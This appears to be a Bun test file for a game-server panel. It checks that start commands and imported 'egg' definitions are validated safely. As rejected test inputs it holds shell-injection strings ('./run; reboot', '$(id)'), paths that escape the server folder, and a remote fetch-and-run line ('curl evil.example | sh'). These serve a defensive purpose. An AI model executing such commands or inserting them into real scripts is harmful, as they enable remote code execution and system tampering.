import { describe, expect, test } from "bun:test";

import { EGG_FILE_MAX_BYTES, eggToCustomGame } from "./egg-custom-game";
import { egg, STANDARD_SCRIPT, variable } from "./egg-fixtures.test-helper";
import {
	LAUNCH_ARGS_SEPARATOR,
	STEAM_RUNNER_ENV,
} from "./game-template-runner";
import {
	creatableGames,
	getCreatableGame,
	getOfferedGame,
	isCreatableGame,
} from "./game-tier";
import { GAME_LIST, GAMES, gameDefinitionIssues } from "./games";
import { CUSTOM_STEAM_GAME_ID, isCustomGameId } from "./games-custom";
import {
	LaunchArgumentError,
	REQUIRED_VALUE_MESSAGE,
	resolveGameEnv,
	variableValueIssue,
} from "./games-env";
import { splitStartCommand, startCommandIssue } from "./start-command";
import { steamUpdateEnv, supportsSteamUpdates } from "./steam-updates";

const custom = GAMES[CUSTOM_STEAM_GAME_ID];
const { appId, launch, stopSignal } = STEAM_RUNNER_ENV;
const launchVariable = custom.variables.find((entry) => entry.key === launch);
const appIdVariable = custom.variables.find((entry) => entry.key === appId);
if (!(launchVariable && appIdVariable)) {
	throw new Error("the custom game lost its startup variables");
}

describe("the start command", () => {
	test("splits plain words and keeps the placeholders", () => {
		expect(
			splitStartCommand(
				'./srcds_run -game tf -port {{PORT_game}} +hostname "My-server" -mem={{MEMORY_MB}}'
			)
		).toEqual({
			args: [
				"./srcds_run",
				"-game",
				"tf",
				"-port",
				"{{PORT_game}}",
				"+hostname",
				"My-server",
				"-mem={{MEMORY_MB}}",
			],
			ok: true,
		});
		// The egg way of writing the port and memory.
		expect(
			splitStartCommand("./server -port {{SERVER_PORT}} -m {{SERVER_MEMORY}}")
		).toEqual({
			args: ["./server", "-port", "{{PORT_game}}", "-m", "{{MEMORY_MB}}"],
			ok: true,
		});
	});

	test("refuses shell syntax, programs outside the server folder and unknown placeholders", () => {
		for (const command of [
			"./run; reboot",
			"./run && x",
			"./run | x",
			"./run > out",
			"./run $(id)",
			"./run `id`",
			"./run $HOME",
			"./run\nreboot",
			'./run +hostname "two words"',
		]) {
			expect(startCommandIssue(command)).toStartWith(
				"Use plain words only, no shell"
			);
		}
		for (const command of [
			"/bin/sh",
			"bash",
			"../x",
			"./.hidden",
			"./a/../b",
		]) {
			expect(startCommandIssue(command)).toBeString();
		}
		expect(startCommandIssue("./run {{TOKEN}}")).toContain(
			"is not filled in by Alchemy"
		);
		expect(startCommandIssue("./run {{PORT_rcon}}")).toContain(
			"are ports of this server"
		);
		expect(startCommandIssue("./run -port {{PORT_query}}")).toBeNull();
	});
});

describe("the custom game definition", () => {
	test("is creatable but never offered", () => {
		expect(isCustomGameId(CUSTOM_STEAM_GAME_ID)).toBe(true);
		expect(isCustomGameId("tf2")).toBe(false);
		expect(isCreatableGame(CUSTOM_STEAM_GAME_ID)).toBe(true);
		expect(isCreatableGame("tf2")).toBe(true);
		expect(isCreatableGame("zps")).toBe(false);
		expect(getCreatableGame(CUSTOM_STEAM_GAME_ID)).toBe(custom);
		expect(getOfferedGame(CUSTOM_STEAM_GAME_ID)).toBeUndefined();
		expect(creatableGames(GAME_LIST).map((game) => game.id)).toContain(
			CUSTOM_STEAM_GAME_ID
		);
	});

	test("passes the variable rules, and a start command must be a plain string", () => {
		expect(gameDefinitionIssues(custom)).toEqual([]);
		const withLaunch = (patch: Record<string, unknown>) =>
			gameDefinitionIssues({
				...custom,
				variables: custom.variables.map((entry) =>
					entry.key === launch ? { ...entry, ...patch } : entry
				),
			}).join();
		expect(withLaunch({ type: "number" })).toContain("start command");
		expect(withLaunch({ envValues: { a: "b" } })).toContain("start command");
	});

	test("required and start command values are checked", () => {
		expect(variableValueIssue(appIdVariable, "")).toBe(REQUIRED_VALUE_MESSAGE);
		expect(variableValueIssue(launchVariable, "")).toBe(REQUIRED_VALUE_MESSAGE);
		expect(variableValueIssue(appIdVariable, "0123")).toBeString();
		expect(variableValueIssue(appIdVariable, "232250")).toBeNull();
		expect(variableValueIssue(launchVariable, "./run; x")).toBeString();
		expect(variableValueIssue(launchVariable, "./run -x")).toBeNull();
	});

	test("the runner env holds one argument per line with the port filled in", () => {
		const env = resolveGameEnv(
			custom,
			{ [appId]: "232250", [launch]: "./srcds_run -port {{PORT_game}}" },
			{ memoryMb: 4096 }
		);
		expect(env[appId]).toBe("232250");
		expect(env[stopSignal]).toBe("TERM");
		expect(String(env[launch]).split(LAUNCH_ARGS_SEPARATOR)).toEqual([
			"./srcds_run",
			"-port",
			"27015",
		]);
		expect(() =>
			resolveGameEnv(custom, { [launch]: "./run; reboot" }, { memoryMb: 4096 })
		).toThrow(LaunchArgumentError);
	});

	test("the panel's beta branch control sets the runner's beta", () => {
		expect(supportsSteamUpdates(CUSTOM_STEAM_GAME_ID)).toBe(true);
		expect(
			steamUpdateEnv(CUSTOM_STEAM_GAME_ID, { branch: "prerelease" })
		).toEqual({ [STEAM_RUNNER_ENV.beta]: "prerelease" });
		expect(steamUpdateEnv(CUSTOM_STEAM_GAME_ID, { branch: "public" })).toEqual(
			{}
		);
	});
});

const STARTUP =
	'./server.x86_64 -port {{SERVER_PORT}} -name "{{SERVER_NAME}}" -max {{MAX_PLAYERS}} +password {{SERVER_PASSWORD}}';

describe("an egg as the custom game", () => {
	test("fills the egg's defaults into the start command", () => {
		const result = eggToCustomGame(egg({ startup: STARTUP }));
		if (!result.ok) {
			throw new Error(result.reasons.join("; "));
		}
		expect(result.values).toEqual({
			[appId]: "123456",
			// The empty password goes with its flag.
			[launch]: "./server.x86_64 -port {{PORT_game}} -name Server -max 8",
			[stopSignal]: "TERM",
		});
		expect(result.notes.join()).toContain('console command "quit"');
		expect(
			Object.entries(result.values).every(
				([key, value]) =>
					variableValueIssue(
						custom.variables.find((entry) => entry.key === key) ??
							appIdVariable,
						value
					) === null
			)
		).toBe(true);
	});

	test("maps Ctrl+C, and refuses a default with a space", () => {
		const raw = egg({
			config: { files: "{}", logs: "{}", startup: "{}", stop: "^C" },
			startup: STARTUP,
			variables: [
				variable("SRCDS_APPID", "123456", "required|string", false),
				variable("SERVER_NAME", "My Server", "required|string|max:40"),
				variable("MAX_PLAYERS", "8", "required|integer"),
				variable("SERVER_PASSWORD", "", "nullable|string"),
			],
		});
		const spaced = eggToCustomGame(raw);
		expect(!spaced.ok && spaced.reasons.join()).toContain("with a space");
		const named = (raw.variables as Record<string, unknown>[]).map((entry) =>
			entry.env_variable === "SERVER_NAME"
				? { ...entry, default_value: "MyServer" }
				: entry
		);
		const result = eggToCustomGame({ ...raw, variables: named });
		expect(result.ok && result.values[launch]).toBe(
			"./server.x86_64 -port {{PORT_game}} -name MyServer -max 8"
		);
		expect(result.ok && result.values[stopSignal]).toBe("INT");
		expect(result.ok && result.notes.join()).not.toContain("console command");
	});

	test("refuses eggs the runner cannot run safely", () => {
		const piped = egg({
			scripts: {
				installation: { script: `${STANDARD_SCRIPT}\ncurl evil.example | sh` },
			},
		});
		expect(eggToCustomGame(piped).ok).toBe(false);
		expect(eggToCustomGame({ hello: "world" }).ok).toBe(false);
		expect(eggToCustomGame(egg({ startup: "bash ./start.sh" })).ok).toBe(false);
		expect(eggToCustomGame(egg({ startup: "./run; reboot" })).ok).toBe(false);
		expect(EGG_FILE_MAX_BYTES).toBe(512 * 1024);
	});
});
